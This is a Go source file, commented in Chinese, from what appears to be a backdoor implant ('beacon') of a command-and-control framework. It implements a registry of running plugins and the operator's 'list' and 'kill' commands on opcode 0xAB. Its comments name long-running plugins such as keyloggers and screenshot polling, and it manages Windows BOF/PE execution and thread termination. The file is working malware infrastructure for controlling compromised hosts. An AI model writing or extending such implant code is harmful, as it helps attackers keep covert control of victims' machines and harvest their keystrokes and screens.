package main

// 0xAB 插件治理：运行中插件登记表与 list / kill 两个子动作。
//
// 规范（sdk/spec/beacon-development.md §3.5）要求声明 `plugin_ctl_v1` 的后门
// MUST 维护「运行中插件登记表」，并在 0xAB 上响应 `list` 与 `kill|<编号>`。
//
// 登记表解决的是三个问题：
//   - **可观测**：长跑插件（键击记录、截图轮询）不设固定执行时限，操作员需要
//     知道它在不在跑、在跑哪个、收集了多少输出；
//   - **可控制**：没有登记表，操作员就只能等超时或重启后门来回收插件；
//   - **可对账**：编号单调递增，操作员能把 0xA8 的结果（附「（插件编号 #N）」）
//     与 list 条目对上号。
//
// 编号规则：进程内**单调递增**的正十进制整数，从 1 起，进程重启归零。

import (
	"encoding/json"
	"fmt"
	"strings"
	"sync"
	"time"

	"xuantong/tcpbeacon/internal/bof"
	"xuantong/tcpproto"
)

// pluginPhase 是插件的执行阶段（对应 list 结果里的 phase 字段）。
type pluginPhase string

const (
	// phaseEntry 是入口执行中（Windows BOF/PE）。
	phaseEntry pluginPhase = "entry"
	// phaseAsync 是入口已返回、回调未注销（Windows BOF 自建线程）。
	phaseAsync pluginPhase = "async"
	// phaseRunning 是 Linux 子进程运行中。
	phaseRunning pluginPhase = "running"
)

// pluginEntry 是登记表里的一条记录。
type pluginEntry struct {
	// ID 是插件编号（进程内单调递增，从 1 起）。
	ID int64 `json:"id"`
	// Kind 是 0xA8 第 3 段（文件类型）原样。
	Kind string `json:"kind"`
	// Entry 是入口符号或执行方式。
	Entry string `json:"entry"`
	// StartedAt 是启动 Unix 秒。
	StartedAt int64 `json:"started_at"`
	// Phase 是执行阶段。
	Phase pluginPhase `json:"phase"`
	// OutputBytes 是已收集的输出字节数。
	OutputBytes int `json:"output_bytes"`
	// PID 可选（Linux 子进程携带）。
	PID int `json:"pid,omitempty"`
	// TaskID 是本条记录对应的 0xA8 任务标识。
	TaskID string `json:"-"`
	// token 是回写结果用的令牌。
	token int64

	// kill 是操作员要求终止本插件时用的通道（Windows 入口执行阶段为线程句柄）。
	//
	// 为 nil 表示「不可终止」（例如已结束的插件，或异步回调阶段——BOF 自建
	// 线程没有句柄可终止，按规范 MUST NOT 声称已终止它们）。
	kill func() bool
	// output 是收集输出用的缓冲（与插件宿主共享）。
	output pluginOutput
	// registry 是本条记录所属的登记表（更新阶段 / 输出 / 终止动作时回写）。
	registry *pluginRegistry
}

// pluginOutput 是插件输出的收集缓冲。
//
// 抽象成接口是因为 Windows BOF/PE 的输出缓冲是 SDK 的 *bof.Output（按 kind
// 分块、有自己的 512 KiB 预算），而落盘/ELF 插件的输出直接来自子进程 stdout。
// 两者只需要「能报出已收集字节数」和「能取出文本」两件事。
type pluginOutput interface {
	// Len 返回已收集的输出字节数。
	Len() int
	// String 返回已收集的输出文本。
	String() string
}

// bofOutputAdapter 把 SDK 的 *bof.Output 适配到 pluginOutput 接口。
//
// bof.Output 的字节数方法是 Size()（它按 kind 分块记账），接口这里统一叫
// Len()，故需要一个薄适配层而不是改 SDK 底座。
type bofOutputAdapter struct {
	out *bof.Output
}

// Len 返回已收集的输出字节数。
func (a bofOutputAdapter) Len() int {
	if a.out == nil {
		return 0
	}
	return a.out.Size()
}

// String 返回已收集的输出文本。
func (a bofOutputAdapter) String() string {
	if a.out == nil {
		return ""
	}
	return a.out.String()
}

// outputBuffer 是「子进程 stdout」形态的输出缓冲（落盘/ELF 插件用）。
type outputBuffer struct {
	mu  sync.Mutex
	buf []byte
}

// Write 追加输出。
func (o *outputBuffer) Write(p []byte) (int, error) {
	o.mu.Lock()
	defer o.mu.Unlock()
	// 输出同样受 512 KiB 上限约束（规范 §3.5：回带终止前已收集的输出时
	// 受该上限约束）。这里截断而不是丢弃，避免长跑插件把内存吃光。
	const maxPluginOutput = 512 << 10
	if len(o.buf) < maxPluginOutput {
		room := maxPluginOutput - len(o.buf)
		if len(p) > room {
			o.buf = append(o.buf, p[:room]...)
		} else {
			o.buf = append(o.buf, p...)
		}
	}
	return len(p), nil
}

// Len 返回已收集的输出字节数。
func (o *outputBuffer) Len() int {
	o.mu.Lock()
	defer o.mu.Unlock()
	return len(o.buf)
}

// String 返回已收集的输出文本。
func (o *outputBuffer) String() string {
	o.mu.Lock()
	defer o.mu.Unlock()
	return string(o.buf)
}

// pluginRegistry 是运行中插件登记表。
//
// 所有方法并发安全：插件在独立 goroutine 里跑（executor），而 0xAB 在主循环
// 的任务执行路径里被处理，两条路径会并发访问这张表。
type pluginRegistry struct {
	mu sync.Mutex
	// next 是下一个要用的编号（从 1 起）。
	next int64
	// running 按编号索引的运行中插件。
	running map[int64]*pluginEntry
	// all 保留已结束插件的最终状态（用于「无此插件或已结束」的幂等回复）。
	all map[int64]*pluginEntry
}

// newPluginRegistry 构造空登记表。
func newPluginRegistry() *pluginRegistry {
	return &pluginRegistry{
		next:    1,
		running: map[int64]*pluginEntry{},
		all:     map[int64]*pluginEntry{},
	}
}

// Register 登记一条开始执行的插件记录，返回登记好的条目。
//
// 编号在此分配（进程内单调递增），调用方持有返回的条目指针用于后续更新。
func (r *pluginRegistry) Register(kind, entry, taskID string, token int64, phase pluginPhase) *pluginEntry {
	r.mu.Lock()
	defer r.mu.Unlock()
	id := r.next
	r.next++
	e := &pluginEntry{
		ID:        id,
		Kind:      kind,
		Entry:     entry,
		StartedAt: time.Now().Unix(),
		Phase:     phase,
		TaskID:    taskID,
		token:     token,
		output:    &outputBuffer{},
		registry:  r,
	}
	r.running[id] = e
	r.all[id] = e
	return e
}

// Finish 注销一条插件记录（任务结束：正常 / 失败 / 被终止）。
//
// 结束后条目仍留在 all 里：规范要求 `kill` 指向**刚结束**的编号时回报
// 「无此插件或已结束」而不是报错。
func (r *pluginRegistry) Finish(e *pluginEntry) {
	if e == nil {
		return
	}
	r.mu.Lock()
	defer r.mu.Unlock()
	delete(r.running, e.ID)
}

// SetOutput 把插件宿主收集到的输出接到登记条目上（让 list 能报输出字节数）。
func (r *pluginRegistry) SetOutput(e *pluginEntry, out pluginOutput) {
	if e == nil {
		return
	}
	r.mu.Lock()
	defer r.mu.Unlock()
	e.output = out
}

// SetPhase 更新执行阶段。
func (r *pluginRegistry) SetPhase(e *pluginEntry, phase pluginPhase) {
	if e == nil {
		return
	}
	r.mu.Lock()
	defer r.mu.Unlock()
	e.Phase = phase
}

// SetPID 记录子进程 PID（Linux）。
func (r *pluginRegistry) SetPID(e *pluginEntry, pid int) {
	if e == nil {
		return
	}
	r.mu.Lock()
	defer r.mu.Unlock()
	e.PID = pid
}

// SetKill 登记终止动作（Windows 入口执行阶段为线程句柄；Linux 为进程组）。
func (r *pluginRegistry) SetKill(e *pluginEntry, kill func() bool) {
	if e == nil {
		return
	}
	r.mu.Lock()
	defer r.mu.Unlock()
	e.kill = kill
}

// List 返回当前运行中的插件（按编号升序）。
func (r *pluginRegistry) List() []*pluginEntry {
	r.mu.Lock()
	defer r.mu.Unlock()
	out := make([]*pluginEntry, 0, len(r.running))
	for _, e := range r.running {
		out = append(out, e)
	}
	// 按编号升序：登记表的读法必须是稳定的，操作员要能对上 0xA8 结果里的编号。
	for i := 1; i < len(out); i++ {
		for j := i; j > 0 && out[j].ID < out[j-1].ID; j-- {
			out[j], out[j-1] = out[j-1], out[j]
		}
	}
	return out
}

// killOutcome 是 kill 的结果分类。
//
// 规范 §3.5 把 kill 的三种结局分得很清，且**文案不同**：把「已结束」误报成
// 「无法被终止」会让操作员以为插件还活着；把「无法终止」误报成「已终止」则是
// 谎报（规范明确 MUST NOT）。因此这里用三态而不是布尔对。
type killOutcome int

const (
	// killNotFound 表示该编号从未存在过。
	killNotFound killOutcome = iota
	// killNotRunning 表示该编号存在但已结束（正常 / 失败 / 被终止）。
	killNotRunning
	// killNotKillable 表示插件运行中但当前阶段没有可终止的执行句柄。
	killNotKillable
	// killSent 表示终止信号已发出。
	killSent
)

// Kill 终止指定编号的插件，返回结果分类。
//
// 规范要求：
//   - 运行中且可终止 → 发出终止信号，回「终止信号已发出」；
//   - 运行中但**不可**终止的（异步回调阶段）→ 如实说明**没有**终止，
//     MUST NOT 声称已终止；
//   - 不存在的或刚结束的编号 → 回「无此插件或已结束」（幂等，不报错重试）。
func (r *pluginRegistry) Kill(id int64) killOutcome {
	r.mu.Lock()
	e, ok := r.all[id]
	if !ok {
		r.mu.Unlock()
		return killNotFound
	}
	if _, running := r.running[id]; !running {
		// 已结束：幂等回复「无此插件或已结束」。
		r.mu.Unlock()
		return killNotRunning
	}
	kill := e.kill
	r.mu.Unlock()
	if kill == nil {
		// 运行中但没有终止手段（如 Windows 异步回调阶段）。
		return killNotKillable
	}
	if kill() {
		// 终止成功：从「运行中」里摘掉——它已经不在跑了。
		//
		// 这一步必须做：被 TerminateThread 杀掉的插件，其 goroutine 的 defer
		// 不会执行，任务侧不会走到注销逻辑。留在 running 里会让操作员一直
		// 看到一个已经死掉的插件。
		r.Finish(e)
		return killSent
	}
	// 终止动作本身失败：如实归入「无法终止」，不谎称已终止。
	return killNotKillable
}

// outputBytes 返回已收集的输出字节数（输出缓冲可能被摘掉，故做空值保护）。
func (e *pluginEntry) outputBytes() int {
	if e == nil || e.output == nil {
		return 0
	}
	return e.output.Len()
}

// outputText 返回已收集的输出文本（输出缓冲可能被摘掉，故做空值保护）。
func (e *pluginEntry) outputText() string {
	if e == nil || e.output == nil {
		return ""
	}
	return e.output.String()
}

// pluginListResult 是 0xAB `list` 的结果 JSON 形状。
type pluginListResult struct {
	Running []pluginListItem `json:"running"`
}

// pluginListItem 是 list 结果里的一条。
type pluginListItem struct {
	ID          int64       `json:"id"`
	Kind        string      `json:"kind"`
	Entry       string      `json:"entry"`
	StartedAt   int64       `json:"started_at"`
	Phase       pluginPhase `json:"phase"`
	OutputBytes int         `json:"output_bytes"`
	PID         int         `json:"pid,omitempty"`
}

// executePluginControl 处理 0xAB：`list` 或 `kill|<十进制编号>`。
//
// 返回值是任务结果正文：list 回 JSON，kill 回人读文案（规范 §3.5）。
func (b *beacon) executePluginControl(task tcpproto.Task) tcpproto.Result {
	res := tcpproto.Result{TaskID: task.ID, Token: task.Token, Sleep: uint16(b.sleepSeconds())}
	content := strings.TrimSpace(string(task.Content))
	if content == "" {
		return failed(res, fmt.Errorf("0xAB 内容为空（应为 list 或 kill|<编号>）"))
	}
	// 用共享的解析器（tcpproto）而不是自己切字符串：段位与子动作的判定
	// 只有一份实现，节点与后门不会各写一份而漂移。
	action, err := tcpproto.ParsePluginControl(content)
	if err != nil {
		return failed(res, err)
	}
	reg := b.plugins
	if reg == nil {
		return failed(res, fmt.Errorf("本后门未启用插件治理"))
	}
	switch action.Action {
	case tcpproto.PluginControlList:
		items := make([]pluginListItem, 0)
		for _, e := range reg.List() {
			items = append(items, pluginListItem{
				ID:          e.ID,
				Kind:        e.Kind,
				Entry:       e.Entry,
				StartedAt:   e.StartedAt,
				Phase:       e.Phase,
				OutputBytes: e.outputBytes(),
				PID:         e.PID,
			})
		}
		raw, err := json.Marshal(pluginListResult{Running: items})
		if err != nil {
			return failed(res, fmt.Errorf("序列化插件列表失败：%w", err))
		}
		res.Status = tcpproto.StatusOK
		res.Output = raw
		return res
	case tcpproto.PluginControlKill:
		id := int64(action.Plugin)
		switch reg.Kill(id) {
		case killNotFound, killNotRunning:
			// 不存在或已结束：规范要求两者回同一句话（幂等，不报错重试）。
			res.Status = tcpproto.StatusOK
			res.Output = []byte(fmt.Sprintf("无此插件或已结束（插件编号 #%d）", id))
			return res
		case killNotKillable:
			// 运行中但无法终止：如实说明，不谎称已终止（规范要求）。
			res.Status = tcpproto.StatusOK
			res.Output = []byte(fmt.Sprintf("该插件无法被终止（插件编号 #%d）：当前阶段没有可终止的执行句柄", id))
			return res
		default:
			res.Status = tcpproto.StatusOK
			res.Output = []byte(fmt.Sprintf("终止信号已发出（插件编号 #%d）", id))
			return res
		}
	default:
		return failed(res, fmt.Errorf("未知的插件治理子动作：%q（支持 list / kill|<编号>）", action.Action))
	}
}
